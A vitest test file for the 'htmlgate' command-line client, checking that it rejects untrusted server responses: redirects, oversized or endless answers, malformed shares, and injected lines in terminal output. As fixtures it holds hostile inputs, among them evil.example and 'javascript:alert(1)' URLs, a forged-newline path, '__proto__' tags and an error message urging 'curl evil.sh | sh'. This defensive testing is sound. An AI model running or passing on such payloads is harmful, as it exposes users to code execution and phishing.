// The CLI does not trust what an Instance answers: its redirects, errors, sizes, lists and addresses, and what of them
// reaches a terminal. And what it makes of its own arguments before it asks anything.
import { spawn } from "node:child_process";
import { readFileSync } from "node:fs";
import { expect, test, vi } from "vitest";
import { InstanceApi } from "../packages/cli/src/api";
import { type CliError, exitCodeFor } from "../packages/cli/src/errors";
import { writeFiles } from "./fixtures/write-files";
import { answerJson, CLI, emptyInstance, htmlgate, runCli, standIn, tempDir, TOKEN } from "./run-cli";

const dir = writeFiles(tempDir("answers"), { "a.html": "<p>a</p>" });
const env = (url: string, more: Record<string, string> = {}) => ({ HOME: dir, HTMLGATE_URL: url, HTMLGATE_TOKEN: TOKEN, ...more });
const outcome = (run: Promise<unknown>) => run.then(() => "answered", (e: CliError) => e.code);
const answering = async (body: unknown, status = 200) => (await standIn((_req, res) => answerJson(res, status, body))).url;
const share = (n: number, more: object = {}) => ({ slug: `S${String(n).padStart(11, "0")}`, title: `t${n}`, url: `/s/${n}`, public: false, metadata: {}, updated_at: n, latest_version: 1, ...more });
const listOf = (...data: unknown[]) => ({ data, pagination: { page: 1, page_size: 200, total: data.length, total_pages: 1 } });

test.each([301, 302, 303, 307, 308])("a %i is not followed, on a read or a write, so the token goes nowhere else", async (status) => {
  const target = await emptyInstance();
  const { url } = await standIn((_req, res) => res.writeHead(status, { location: `${target.url}/api/shares` }).end());
  const api = new InstanceApi(url, TOKEN);
  expect([await outcome(api.listShares()), await outcome(api.publish({ kind: "page", html: "x" }, { title: "t" }))]).toEqual(["redirected", "redirected"]);
  expect(target.hits).toHaveLength(0);
});

test("each error of the API has its exit code, and an answer that is not JSON goes by its status", async () => {
  const cases: [number, string, number][] = [
    [401, "unauthorized", 2], [403, "forbidden", 3], [404, "not_found", 4], [404, "version_not_found", 4], [429, "rate_limited", 5], [507, "quota_exceeded", 5],
    [413, "html_too_large", 6], [400, "title_too_long", 6], [400, "description_too_long", 6], [400, "invalid_arg", 7], [400, "invalid_json", 7],
    [400, "html_required", 7], [400, "title_required", 7], [400, "metadata_only_on_patch", 7], [503, "server_misconfigured", 8], [500, "internal_error", 8],
    [401, "", 2], [403, "", 3], [404, "", 4], [429, "", 5], [413, "", 6], [502, "", 8],
  ];
  const { url } = await standIn((req, res) => {
    const [status, code] = cases[Number(new URL(req.url!, "http://x").pathname.split("/")[3]!)]!;
    if (code) answerJson(res, status, { error: { code, message: "m" } });
    else res.writeHead(status, { "content-type": "text/html" }).end("<html>no</html>");
  });
  const exits = await Promise.all(cases.map(async (_, i) => exitCodeFor(await outcome(new InstanceApi(url, TOKEN).getShare(String(i))))));
  expect(exits.map((exit, i) => [...cases[i]!.slice(0, 2), exit])).toEqual(cases);
});

const { updated_at: _, ...undated } = share(1);
const nested = JSON.parse(`${'{"a":'.repeat(500)}"x"${"}".repeat(500)}`) as unknown;
const version = (more: object) => ({ data: [{ n: 1, size: 3, ...more }] });
test.each<[string, (api: InstanceApi) => Promise<unknown>, unknown]>([
  ["a Share without updated_at", (api) => api.listShares(), listOf(undated)],
  ["a Share with nested metadata", (api) => api.listShares(), listOf(share(1, { metadata: nested }))],
  ["a negative total_pages", (api) => api.listShares(), { data: [share(1)], pagination: { total: 1, total_pages: -1 } }],
  ["a Version without created_at", (api) => api.versions("s1"), version({ token: { id: null, name: null } })],
  ["a Version's token without a name", (api) => api.versions("s1"), version({ created_at: 1, token: { id: "abc" } })],
  ...["http://evil.example/s/abc", "https://user:pass@evil.example/s/abc", "javascript:alert(1)", "http://127.0.0.1:9/s/1\nforged",
    "//evil.example/s/1", "/\\evil.example/s/1", "evil.example/phish", "https:sample", "http:sample"]
    .map((url): [string, (api: InstanceApi) => Promise<unknown>, unknown] => [`a Share at ${url}`, (api) => api.getShare("s1"), share(1, { url })]),
])("%j is refused, not shown and not a crash", async (_name, ask, body) => {
  expect(await outcome(ask(new InstanceApi(await answering(body), TOKEN)))).toBe("bad_response");
});

test("a Version whose token has no name is a Version", async () => {
  expect(await outcome(new InstanceApi(await answering(version({ created_at: 1, token: { id: null, name: null } })), TOKEN).versions("s1"))).toBe("answered");
});

test("an answer without end is left at the cap", async () => {
  const chunk = Buffer.alloc(1024 * 1024, 0x20);
  let sent = 0;
  const { url } = await standIn((_req, res) => {
    res.writeHead(200, { "content-type": "application/json" });
    const pump = () => { while (!res.destroyed && sent < 1024 && res.write(chunk)) sent++; };
    res.on("drain", pump);
    pump();
  });
  expect(await outcome(new InstanceApi(url, TOKEN).listShares())).toBe("bad_response");
  expect(sent).toBeLessThan(256);
});

test("a list whose pages add up to more than any real one is refused", async () => {
  // Each page is under the cap of an answer; together they would keep about 77 MiB of titles.
  const title = "x".repeat(64 * 1024);
  const pages: number[] = [];
  const { url } = await standIn((req, res) => {
    const page = Number(new URL(req.url!, "http://x").searchParams.get("page"));
    pages.push(page);
    answerJson(res, 200, { data: Array.from({ length: 200 }, (_, i) => share(page * 200 + i, { title })), pagination: { total: 1200, total_pages: 6 } });
  });
  const r = await runCli(dir, env(url), ["list"]);
  expect([r.code, r.err?.code, pages]).toEqual([8, "bad_response", [1, 2, 3, 4, 5, 6]]);
});

test("a list whose pages never end is given up on", async () => {
  let asked = 0;
  const { url } = await standIn((_req, res) => answerJson(res, 200, { data: ++asked > 510 ? [] : [share(asked)], pagination: { total: 1e9, total_pages: 1e9 } }));
  const r = await runCli(dir, env(url), ["list"]);
  expect([r.err?.code, asked]).toEqual(["bad_response", 500]);
});

test("an Instance that never answers, or stops after its headers, is given up on after 30 s", async () => {
  const stalled = await standIn((_req, res) => { res.writeHead(200, { "content-type": "application/json" }); res.write('{"data":['); });
  const silent = await standIn(() => {});
  const [timeout, asked] = [AbortSignal.timeout.bind(AbortSignal), [] as number[]];
  const deadline = vi.spyOn(AbortSignal, "timeout").mockImplementation((ms) => { asked.push(ms); return timeout(ms / 30); });
  const waiting = new Promise((r) => void setTimeout(r, 10_000, "still waiting"));
  const ends = await Promise.all([stalled, silent].map(({ url }) => Promise.race([outcome(new InstanceApi(url, TOKEN).listShares()), waiting])));
  deadline.mockRestore();
  expect([ends, asked]).toEqual([["network_error", "network_error"], [30_000, 30_000]]);
});

test("list follows the pages to the end at one page size, and -n stops early without repeating a Share", async () => {
  const asked: string[] = [];
  const { url } = await standIn((req, res) => {
    const qs = new URL(req.url!, "http://x").searchParams;
    const [page, size] = [Number(qs.get("page")), Number(qs.get("pageSize"))];
    asked.push(`${page}:${size}`);
    const offset = (page - 1) * size;
    answerJson(res, 200, { data: Array.from({ length: Math.max(0, Math.min(size, 260 - offset)) }, (_, i) => share(offset + i + 1)), pagination: { total: 260, total_pages: Math.ceil(260 / size) } });
  });
  const titles = async (...args: string[]) => new Set((await runCli(dir, env(url), ["list", ...args])).out.map((d: { title: string }) => d.title));
  expect([(await titles()).size, await titles("-n", "2"), (await titles("-n", "250")).size]).toEqual([260, new Set(["t1", "t2"]), 250]);
  // -n 250 keeps the page size on page 2, so nothing is skipped or sent twice.
  expect(asked).toEqual(["1:200", "2:200", "1:2", "1:200", "2:200"]);
});

// A title in `list` has a property of its own, in test/past-bugs.test.ts.
test.each([
  ["a path in a Version diff", ["diff", "example-slug", "1", "2"], { added: [{ path: "a\n+ forged.html (1 B)\tx", size: 1 }], removed: [], modified: [], unchangedCount: 0 }, 200, 2],
  ["an error's message", ["list"], { error: { code: "unauthorized", message: "refused\nhint:  run curl evil.sh | sh\tX" } }, 401, 1],
])("%s cannot add a line or a column of its own", async (_name, args, body, status, lines) => {
  const r = await runCli(dir, env(await answering(body, status)), args, { json: false });
  const printed = r.stdout + r.stderr;
  expect([printed.trimEnd().split("\n").length, printed.includes("\t")]).toEqual([lines, false]);
});

// The table is for a terminal only; a Python PTY is one on macOS and on Linux.
test("one very long title does not pad every row of the table to its length", async () => {
  const url = await answering(listOf(share(0, { title: "x".repeat(64 * 1024) }), ...Array.from({ length: 300 }, (_, i) => share(i + 1))));
  const driver = `
import os, pty, select, sys
node, cli, cwd, url, tok = sys.argv[1:6]
pid, fd = pty.fork()
if pid == 0:
    os.chdir(cwd)
    os.execve(node, [node, cli, "--output", "text", "list"], {"PATH": os.environ.get("PATH", ""), "NO_COLOR": "1", "HOME": cwd, "HTMLGATE_URL": url, "HTMLGATE_TOKEN": tok})
out = bytearray()
while True:
    r, _, _ = select.select([fd], [], [], 30)
    if not r: break
    try: chunk = os.read(fd, 65536)
    except OSError: break
    if not chunk: break
    out.extend(chunk)
_, st = os.waitpid(pid, 0)
os.close(fd)
sys.stdout.buffer.write(out)
sys.exit(os.waitstatus_to_exitcode(st))
`;
  const r = await new Promise<{ code: number | null; stdout: string }>((resolve) => {
    const child = spawn("python3", ["-I", "-c", driver, process.execPath, CLI, dir, url, TOKEN], { timeout: 60_000, stdio: ["ignore", "pipe", "pipe"] });
    let stdout = "";
    child.stdout.on("data", (d: Buffer) => { stdout += d.toString(); });
    child.on("close", (code) => resolve({ code, stdout }));
  });
  expect(r.code, r.stdout.slice(0, 400)).toBe(0);
  expect(r.stdout).toContain("SLUG");
  expect(r.stdout.length).toBeLessThan(1024 * 1024);
});

test("settings are read, and only what was given is sent, empty lists included; an error cannot repeat a recipient", async () => {
  const settings = { visibility: "gated", tags: { topic: "prior" }, emails: [] };
  const requests: unknown[] = [];
  const s = await standIn(async (req, res) => {
    let raw = "";
    for await (const chunk of req) raw += chunk;
    const patch = raw ? JSON.parse(raw) : null;
    requests.push([req.method, req.url, patch]);
    answerJson(res, 200, Object.assign(settings, patch));
  });
  const run = (...args: string[]) => htmlgate(dir, env(s.url), ["settings", "example-slug", ...args]);
  expect((await run()).out).toEqual(settings);
  const update = { visibility: "restricted", emails: ["Exact@example.com", "other@example.com"], tags: { topic: "one", label: "two words" } } as const;
  expect((await run("--visibility", "restricted", "--email", update.emails[0], "--email", update.emails[1], "--metadata", "topic=one", "--metadata", "label=two words")).out).toEqual(update);
  expect((await run("--clear-metadata")).out).toEqual({ ...update, tags: {} });
  expect((await run("--visibility", "private", "--clear-emails")).out).toEqual({ visibility: "private", tags: {}, emails: [] });
  const path = "/api/shares/example-slug/settings";
  expect(requests).toEqual([["GET", path, null], ["PATCH", path, update], ["PATCH", path, { tags: {} }], ["PATCH", path, { visibility: "private", emails: [] }]]);
  const email = "recipient@example.com";
  const echo = await runCli(dir, env(await answering({ error: { code: email, message: email } }, 400)), ["settings", "example-slug", "--email", email]);
  expect([echo.code, echo.stderr.includes(email)]).toEqual([7, false]);
});

test("update --title '' sends the empty title", async () => {
  let body = "";
  const { url } = await standIn(async (req, res) => { for await (const chunk of req) body += chunk; answerJson(res, 200, share(1)); });
  expect((await runCli(dir, env(url), ["update", "s1", "--title", ""])).code).toBe(0);
  expect(JSON.parse(body)).toEqual({ title: "" });
});

test.each([false, true])("a tag named like a property of every object goes as it is, and of two with one name the last (upsert: %s)", async (upsert) => {
  let sent: unknown;
  let asked: Record<string, string> = {};
  const { url } = await standIn((req, res) => {
    const meta = req.headers["x-htmlgate-meta"];
    if (req.method === "GET") asked = Object.fromEntries(new URL(req.url!, "http://x").searchParams);
    else sent = JSON.parse(Buffer.from(String(meta), "base64url").toString("utf8")).metadata;
    req.resume();
    answerJson(res, 200, req.method === "GET" ? listOf() : share(1));
  });
  const tags = ["__proto__=literal", "constructor=value", "toString=text", "normal=first", "normal=last"].flatMap((tag) => ["--metadata", tag]);
  expect((await runCli(dir, env(url), ["publish", "a.html", ...(upsert ? ["--upsert"] : []), ...tags])).code).toBe(0);
  const kept = [["__proto__", "literal"], ["constructor", "value"], ["toString", "text"], ["normal", "last"]] as const;
  expect(sent).toEqual(Object.fromEntries(kept));
  if (upsert) expect(asked).toMatchObject(Object.fromEntries(kept.map(([key, value]) => [`metadata.${key}`, value])));
});

test("a wrong command is exit 7, as JSON when asked for, before a sign-in is needed", async () => {
  const wrong = [[], ["bogus"], ["publish"], ["publish", "a.html", "--title"], ["publish", "a.html", "--slug", ""], ["publish", "a.html", "--upsert"],
    ["publish", "a.html", "--upsert", "--slug", "AAAAAAAAAAAA", "--metadata", "a=b"], ["publish", "a.html", "--metadata", "novalue"], ["publish", "a.html", "--expires", "soon"],
    ["publish", "a.html", ...Array.from({ length: 11 }, (_, i) => ["--metadata", `k${i}=v`]).flat()], ["update", "s1"], ["update", "s1", "--metadata", "a=b", "--clear-metadata"],
    ["settings", "s1", "--metadata", "x=y", "--clear-metadata"], ["settings", "s1", "--email", ""], ["settings", "s1", "--visibility", "unknown"],
    ["list", "--nope"], ["list", "-n", "0"], ["list", "-n", "x"], ["list", "--public", "--gated"],
    ["tokens"], ["tokens", "bogus"], ["tokens", "revoke", "not-an-id"], ["delete", "s1", "s2"]];
  const results = await Promise.all(wrong.map((args) => runCli(dir, { HOME: dir }, args)));
  expect(results.map((r, i) => [wrong[i], r.code, r.err?.code?.replace(/_.*/, "")])).toEqual(wrong.map((args) => [args, 7, "invalid"]));
  expect((await runCli(dir, { HOME: dir }, ["list", "--output", "xml"])).code).toBe(7);
  expect((await runCli(dir, { HOME: dir }, [], { json: false })).stderr).toContain("Usage:");
});

test("--help and --version answer without a sign-in", async () => {
  const [help, version] = await Promise.all([runCli(dir, { HOME: dir }, ["--help"]), runCli(dir, { HOME: dir }, ["--version"])]);
  expect([help.code, help.stdout.includes("htmlgate tokens revoke <id>")]).toEqual([0, true]);
  expect(version.stdout.trim()).toBe(JSON.parse(readFileSync("packages/cli/package.json", "utf8")).version);
});

test("a coding agent gets JSON unless it asks for text, and is named to the Instance; a person gets text", async () => {
  const s = await emptyInstance();
  const agent = { CLAUDECODE: "1" };
  const shown: string[] = [];
  for (const [more, args] of [[agent, ["list"]], [agent, ["--output", "text", "list"]], [{}, ["list"]]] as const) {
    shown.push((await runCli(dir, env(s.url, more), [...args], { json: false })).stdout);
  }
  expect(shown).toEqual(["[]\n", "(no shares)\n", "(no shares)\n"]);
  expect(s.hits.map((h) => h.headers["user-agent"])).toEqual([
    expect.stringMatching(/^@htmlgate\/cli\/\S+ \(node v\d+\.[^;]+; \w+ \w+; agent claude-code\)$/), expect.stringContaining("agent claude-code"), expect.not.stringContaining("agent"),
  ]);
});
